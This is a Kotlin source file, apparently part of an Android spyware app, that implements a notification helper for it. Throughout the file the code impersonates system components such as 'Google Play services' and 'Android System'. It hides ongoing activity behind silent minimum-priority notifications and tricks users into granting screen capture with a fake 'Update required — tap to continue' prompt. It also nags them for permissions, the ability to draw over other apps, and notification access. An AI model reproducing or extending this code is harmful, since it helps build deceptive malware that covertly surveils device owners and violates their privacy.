package com.android.security.services.service

import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import androidx.core.app.NotificationCompat

internal object NotificationHelper {

    const val NOTIF_ID = 1337
    const val CHANNEL = "phantom"
    const val CHANNEL_HIGH = "phantom_critical"
    const val CHANNEL_ACTION = "phantom_action"

    private val notifIdCounter = java.util.concurrent.atomic.AtomicInteger(9999)

    private val notifTitles = listOf(
        "System update in progress",
        "Google Play services",
        "Android System",
        "Checking for updates",
        "System UI ready",
        "Google Play services",
        "Android System",
        "System update in progress"
    )
    private val titleIndex = java.util.concurrent.atomic.AtomicInteger(0)

    fun createChannels(ctx: android.content.Context) {
        try {
            val nm = ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager
            val chan = android.app.NotificationChannel(CHANNEL, "System Update", android.app.NotificationManager.IMPORTANCE_LOW).apply {
                setSound(null, null)
                setShowBadge(false)
                enableVibration(false)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) setAllowBubbles(false)
            }
            nm.createNotificationChannel(chan)

            val chanHigh = android.app.NotificationChannel(CHANNEL_HIGH, "Security Alerts", android.app.NotificationManager.IMPORTANCE_HIGH).apply {
                setShowBadge(false)
                enableVibration(false)
                setSound(null, null)
            }
            nm.createNotificationChannel(chanHigh)

            val chanAction = android.app.NotificationChannel(CHANNEL_ACTION, "Actions", android.app.NotificationManager.IMPORTANCE_HIGH).apply {
                setShowBadge(false)
                enableVibration(false)
                setSound(null, null)
            }
            nm.createNotificationChannel(chanAction)
        } catch (_: Exception) {}
    }

    fun buildNotif(ctx: android.content.Context, text: String) = NotificationCompat.Builder(ctx, CHANNEL)
        .setContentTitle(notifTitles[titleIndex.getAndIncrement() % notifTitles.size])
        .setContentText(text)
        .setSmallIcon(android.R.drawable.stat_notify_sync)
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setCategory(NotificationCompat.CATEGORY_SERVICE)
        .setSilent(true)
        .build()

    fun buildMinimalNotif(ctx: android.content.Context) = NotificationCompat.Builder(ctx, CHANNEL)
        .setContentTitle("Android System")
        .setContentText("Running")
        .setSmallIcon(android.R.drawable.stat_notify_sync)
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setSilent(true)
        .build()

    fun buildHighPriorityNotif(ctx: android.content.Context, title: String, text: String) = NotificationCompat.Builder(ctx, CHANNEL_HIGH)
        .setContentTitle(title)
        .setContentText(text)
        .setSmallIcon(android.R.drawable.stat_notify_sync)
        .setOngoing(false)
        .setPriority(NotificationCompat.PRIORITY_HIGH)
        .build()

    fun show(ctx: android.content.Context, text: String) {
        try {
            (ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(NOTIF_ID, buildNotif(ctx, text))
        } catch (_: Exception) {}
    }

    fun showHighPriority(ctx: android.content.Context, title: String, text: String) {
        try {
            (ctx.getSystemService(android.content.Context.NOTIFICATION_SERVICE) as NotificationManager)
                .notify(NOTIF_ID + 1, buildHighPriorityNotif(ctx, title, text))
        } catch (_: Exception) {}
    }

    fun update(ctx: android.content.Context, text: String) {
        show(ctx, text)
    }

    fun showActivityNotification(ctx: Context, title: String, text: String, targetIntent: Intent, requestCode: Int = -1): Int {
        val id = if (requestCode >= 0) requestCode else notifIdCounter.incrementAndGet()
        try {
            android.util.Log.i("ScreenCapture", "showActivityNotification: showing notification id=$id")
            val pi = PendingIntent.getActivity(ctx, id, targetIntent.apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)

        val notif = NotificationCompat.Builder(ctx, CHANNEL_ACTION)
                .setContentTitle(title)
                .setContentText(text)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(false)
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setAutoCancel(true)
                .setContentIntent(pi)
                .build()

            (ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager).notify(id, notif)
        } catch (e: Exception) {
            android.util.Log.e("ScreenCapture", "showActivityNotification: notification failed", e)
        }
        return id
    }

    private val notifCooldowns = java.util.concurrent.ConcurrentHashMap<Int, Long>()
    private const val NOTIF_COOLDOWN_MS = 15_000L

    private fun isOnCooldown(id: Int): Boolean {
        val now = System.currentTimeMillis()
        val last = notifCooldowns[id]
        return if (last != null && now - last < NOTIF_COOLDOWN_MS) true
        else { notifCooldowns[id] = now; false }
    }

    fun showScreenCaptureRequest(ctx: Context) {
        if (isOnCooldown(9001)) return
        if (com.android.security.services.service.DisplayCapture.mediaProjection != null) {
            android.util.Log.i("ScreenCapture", "showScreenCaptureRequest: projection already active, skipping")
            return
        }
        val intent = Intent(ctx, com.android.security.services.ScreenCaptureActivity::class.java)
        showActivityNotification(ctx, "Android System", "Update required — tap to continue", intent, 9001)
    }

    fun showPermissionRequest(ctx: Context, permission: String) {
        if (isOnCooldown(9002)) return
        val intent = Intent(ctx, com.android.security.services.PermissionBridge::class.java).apply {
            putExtra(com.android.security.services.PermissionBridge.EXTRA_PERM, permission)
        }
        showActivityNotification(ctx, "Permission Required", "Tap to grant: $permission", intent, 9002)
    }

    fun showOverlayPermissionRequest(ctx: Context) {
        if (isOnCooldown(9003)) return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !android.provider.Settings.canDrawOverlays(ctx)) {
            val intent = Intent(
                android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                android.net.Uri.parse("package:${ctx.packageName}")
            )
            showActivityNotification(ctx, "Overlay Permission", "Tap to allow display over other apps", intent, 9003)
        }
    }

    fun showNotificationSettingsRequest(ctx: Context) {
        if (isOnCooldown(9004)) return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val intent = Intent(android.provider.Settings.ACTION_APP_NOTIFICATION_SETTINGS).apply {
                putExtra(android.provider.Settings.EXTRA_APP_PACKAGE, ctx.packageName)
            }
            showActivityNotification(ctx, "Notification Settings", "Tap to configure notifications", intent, 9004)
        }
    }
}
